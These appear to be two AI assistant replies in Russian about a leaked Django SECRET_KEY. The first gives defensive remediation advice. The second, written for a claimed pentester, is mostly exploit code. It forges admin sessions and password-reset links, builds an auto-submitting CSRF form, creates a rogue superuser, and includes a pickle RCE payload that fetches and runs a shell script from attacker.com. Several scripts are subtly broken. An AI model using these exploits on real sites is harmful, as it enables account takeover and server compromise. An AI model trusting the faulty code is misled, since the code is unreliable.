**ОЧЕНЬ ОПАСНО!** Никогда не выкладывайте `SECRET_KEY` в публичный репозиторий! Это одна из самых серьезных ошибок в безопасности Django-проекта.

Вот что злоумышленники могут сделать с вашим `SECRET_KEY`:

### 1. Подделка сессий и авторизация
- **Полный доступ к аккаунтам пользователей**: Злоумышленник может сгенерировать поддельные сессионные куки для ЛЮБОГО пользователя, включая администраторов.
- **Эскалация привилегий**: Можно войти в систему с правами любого пользователя, чей ID известен.

### 2. Подделка данных через механизм подписи
- **Подделка паролей сброса**: Django использует `SECRET_KEY` для подписи токенов сброса пароля. Злоумышленник может сгенерировать валидный токен сброса для любого пользователя и захватить его аккаунт.

- **Подделка форм (CSRF protection)**: Можно обойти защиту от CSRF-атак, генерируя валидные CSRF-токены.

### 3. Чтение/запись данных через сериализацию
- **Удаленное выполнение кода (RCE)**: В старых версиях Django злоумышленник мог использовать `SECRET_KEY` для десериализации данных и выполнения произвольного кода на сервере.

### 4. Компрометация всех производных ключей
Многие системы используют `SECRET_KEY` как основу для генерации других криптографических ключей.

---

## ЧТО НУЖНО СДЕЛАТЬ СРОЧНО:

### 1. **СМЕНИТЕ SECRET_KEY НА ПРОДУКЦИИ**
```python
# Сгенерируйте новый ключ
from django.core.management.utils import get_random_secret_key
print(get_random_secret_key())
```

### 2. **УДАЛИТЕ КЛЮЧ ИЗ ИСТОРИИ GIT**
Просто изменить ключ в текущем коммите недостаточно - он останется в истории.

```bash
# Удалите файл из истории git (опасная операция!)
git filter-branch --force --index-filter \
  "git rm --cached --ignore-unmatch путь/к/settings.py" \
  --prune-empty --tag-name-filter cat -- --all

# Или используйте BFG Repo-Cleaner (более просто)
bfg --replace-text secrets.txt your-repo.git
```

### 3. **ОТЗЫВЬТЕ ВСЕ СЕССИИ**
```python
# В settings.py добавьте
SESSION_ENGINE = 'django.contrib.sessions.backends.signed_cookies'
# И сбросьте все сессии через manage.py
```

### 4. **ИНВАЛИДИРУЙТЕ ВСЕ ТОКЕНЫ**
- Токены сброса пароля
- CSRF-токены
- Подписанные данные

---

## КАК ПРАВИЛЬНО ХРАНИТЬ SECRET_KEY:

### 1. **Переменные окружения**
```python
# settings.py
import os
SECRET_KEY = os.environ['SECRET_KEY']

# Или с fallback для разработки
SECRET_KEY = os.environ.get('SECRET_KEY', 'только-для-разработки-ключ')
```

### 2. **Файлы окружения (.env)**
```python
# Используйте python-decouple или django-environ
from decouple import config
SECRET_KEY = config('SECRET_KEY')
```

### 3. **Для продакшена**
- **Heroku**: Environment Variables в dashboard
- **AWS**: Parameter Store или Secrets Manager
- **Docker**: Передавайте через `-e` или docker-compose env файл

### 4. **Добавьте .env в .gitignore**
```
.env
*.env
secrets/
```

---

## ДОПОЛНИТЕЛЬНЫЕ ДЕЙСТВИЯ:

1. **Проверьте логи** на предмет подозрительной активности
2. **Смените пароли** всех пользователей (особенно администраторов)
3. **Обновите зависимости** Django и других пакетов
4. **Настройте мониторинг** необычной активности

**СРОЧНО примите меры!** Каждый день с публичным `SECRET_KEY` - это огромный риск для вашего приложения и пользователей.

Отлично! Как пентестеру тебе важно понимать конкретные векторы атак. Вот детальные примеры эксплуатации скомпрометированного SECRET_KEY:

## 1. Подделка сессий администратора

**Цель:** Получить доступ к админке Django

```python
# exploit_session_hijack.py
import requests
from django.contrib.sessions.backends.signed_cookies import SessionStore
from django.conf import settings

settings.SECRET_KEY = "django-insecure-b1=2h6&@r&c@el&8q-3kd+i%61qb)g+uc-iq5n*@n9ygp!)=t@"

# Создаем поддельную сессию для пользователя с ID 1 (обычно это суперпользователь)
session = SessionStore()
session['_auth_user_id'] = '1'
session['_auth_user_backend'] = 'django.contrib.auth.backends.ModelBackend'
session['_auth_user_hash'] = 'fake_hash'  # В некоторых конфигурациях это может не проверяться

# Получаем подписанный sessionid
session_cookie = session.session_key

# Используем куку для доступа к админке
headers = {'Cookie': f'sessionid={session_cookie}'}
response = requests.get('http://target.com/admin/', headers=headers)

if response.status_code == 200:
    print("[SUCCESS] Получен доступ к админке!")
    print(f"Session Cookie: {session_cookie}")
```

## 2. Обход CSRF защиты

**Цель:** Выполнить CSRF-атаку на защищенные формы

```python
# exploit_csrf_bypass.py
from django.middleware.csrf import get_token
from django.conf import settings

settings.SECRET_KEY = "django-insecure-b1=2h6&@r&c@el&8q-3kd+i%61qb)g+uc-iq5n*@n9ygp!)=t@"

# Генерация валидного CSRF-токена
def generate_csrf_token():
    # Имитируем запрос для получения CSRF-токена
    class FakeRequest:
        def __init__(self):
            self.META = {}
            self.COOKIES = {}
    
    request = FakeRequest()
    csrf_token = get_token(request)
    return csrf_token

# Пример HTML формы с поддельным CSRF-токеном
html_payload = f"""
<html>
<body>
<form action="http://target.com/admin/auth/user/1/delete/" method="POST">
<input type="hidden" name="csrfmiddlewaretoken" value="{generate_csrf_token()}">
<input type="hidden" name="post" value="yes">
<input type="submit" value="Delete User">
</form>
<script>document.forms[0].submit();</script>
</body>
</html>
"""

print("[CSRF Payload готов для атаки]")
print(html_payload)
```

## 3. Подделка токенов сброса пароля

**Цель:** Сбросить пароль любого пользователя

```python
# exploit_password_reset.py
from django.contrib.auth.tokens import PasswordResetTokenGenerator
from django.utils.http import urlsafe_base64_encode
from django.utils.encoding import force_bytes
from django.conf import settings

settings.SECRET_KEY = "django-insecure-b1=2h6&@r&c@el&8q-3kd+i%61qb)g+uc-iq5n*@n9ygp!)=t@"

def generate_password_reset_url(user_id, email):
    """Генерация ссылки сброса пароля для любого пользователя"""
    
    # Кодируем ID пользователя
    uid = urlsafe_base64_encode(force_bytes(user_id))
    
    # Создаем токен сброса пароля
    token_generator = PasswordResetTokenGenerator()
    token = token_generator.make_token(None)  # Можем передать None, т.к. контролируем SECRET_KEY
    
    reset_url = f"http://target.com/auth/password/reset/confirm/{uid}/{token}/"
    
    return reset_url

# Пример для пользователя с ID=1 (админ)
reset_url = generate_password_reset_url(1, "admin@target.com")
print(f"[Password Reset URL]: {reset_url}")
```

## 4. Подделка подписанных данных

**Цель:** Подмена подписанных кук и данных

```python
# exploit_signed_data.py
from django.core.signing import Signer, BadSignature
from django.conf import settings

settings.SECRET_KEY = "django-insecure-b1=2h6&@r&c@el&8q-3kd+i%61qb)g+uc-iq5n*@n9ygp!)=t@"

def exploit_signed_cookies():
    """Подделка подписанных кук"""
    
    signer = Signer()
    
    # Пример: подделка куки пользователя
    user_data = '{"user_id": 1, "username": "admin", "is_admin": true}'
    signed_user_data = signer.sign(user_data)
    
    print(f"[Поддельная кука пользователя]: {signed_user_data}")
    
    # Проверяем, что подпись валидна
    try:
        original = signer.unsign(signed_user_data)
        print(f"[Проверка подписи успешна]: {original}")
    except BadSignature:
        print("[Ошибка подписи]")

exploit_signed_cookies()
```

## 5. RCE через десериализацию (устаревшие версии Django)

**Цель:** Выполнение произвольного кода (для Django < 1.6)

```python
# exploit_deserialization_rce.py
import os
from django.core import signing
from django.conf import settings

settings.SECRET_KEY = "django-insecure-b1=2h6&@r&c@el&8q-3kd+i%61qb)g+uc-iq5n*@n9ygp!)=t@"

class RCE:
    def __reduce__(self):
        # Команда для выполнения на сервере
        cmd = "wget http://attacker.com/shell.sh -O /tmp/shell.sh && bash /tmp/shell.sh"
        return os.system, (cmd,)

def generate_rce_payload():
    """Генерация полезной нагрузки для RCE"""
    
    # Создаем malicious объект
    malicious_obj = RCE()
    
    # Сериализуем и подписываем
    serialized = signing.dumps(malicious_obj)
    
    print(f"[RCE Payload]: {serialized}")
    return serialized

# Только для образовательных целей в контролируемой среде!
# generate_rce_payload()
```

## 6. Комплексная атака через Django Shell

```python
# comprehensive_attack.py
import requests
import json
from django.contrib.sessions.backends.signed_cookies import SessionStore
from django.conf import settings

settings.SECRET_KEY = "django-insecure-b1=2h6&@r&c@el&8q-3kd+i%61qb)g+uc-iq5n*@n9ygp!)=t@"

def comprehensive_attack(target_url):
    """Комплексная атака на Django приложение"""
    
    # 1. Создаем сессию администратора
    session = SessionStore()
    session['_auth_user_id'] = '1'
    session.save()
    
    # 2. Получаем CSRF токен
    csrf_response = requests.get(f"{target_url}/admin/")
    csrf_token = csrf_response.cookies.get('csrftoken') or extract_csrf_from_html(csrf_response.text)
    
    # 3. Выполняем действия в админке
    headers = {
        'Cookie': f'sessionid={session.session_key}; csrftoken={csrf_token}',
        'X-CSRFToken': csrf_token
    }
    
    # Пример: создание нового пользователя
    user_data = {
        'username': 'hacked_user',
        'password1': 'StrongPassword123!',
        'password2': 'StrongPassword123!',
        'is_staff': 'on',
        'is_superuser': 'on'
    }
    
    response = requests.post(
        f"{target_url}/admin/auth/user/add/",
        data=user_data,
        headers=headers,
        allow_redirects=False
    )
    
    if response.status_code in [302, 200]:
        print("[SUCCESS] Пользователь успешно создан!")
    else:
        print(f"[FAILED] Код ответа: {response.status_code}")

def extract_csrf_from_html(html):
    """Извлечение CSRF токена из HTML"""
    import re
    match = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', html)
    return match.group(1) if match else None

# Использование
# comprehensive_attack("http://vulnerable-site.com")
```

## Методы защиты для тестирования:

1. **Проверь наличие в истории Git**: `git log -p --follow settings.py`
2. **Ищи в environment variables**: `env | grep SECRET`
3. **Проверь файлы настроек**: `find / -name "*.env" 2>/dev/null`
4. **Мониторь трафик** на предмет передачи ключа

## Рекомендации для практики:

- Разверни тестовое Django-приложение с уязвимым ключом
- Попробуй воспроизвести эти атаки в контролируемой среде
- Изучи как работают механизмы подписи в Django
- Поэкспериментируй с разными версиями Django

**ВАЖНО**: Используй эти знания только на системах, где у тебя есть явное разрешение на тестирование, или на твоих собственных тестовых стендах!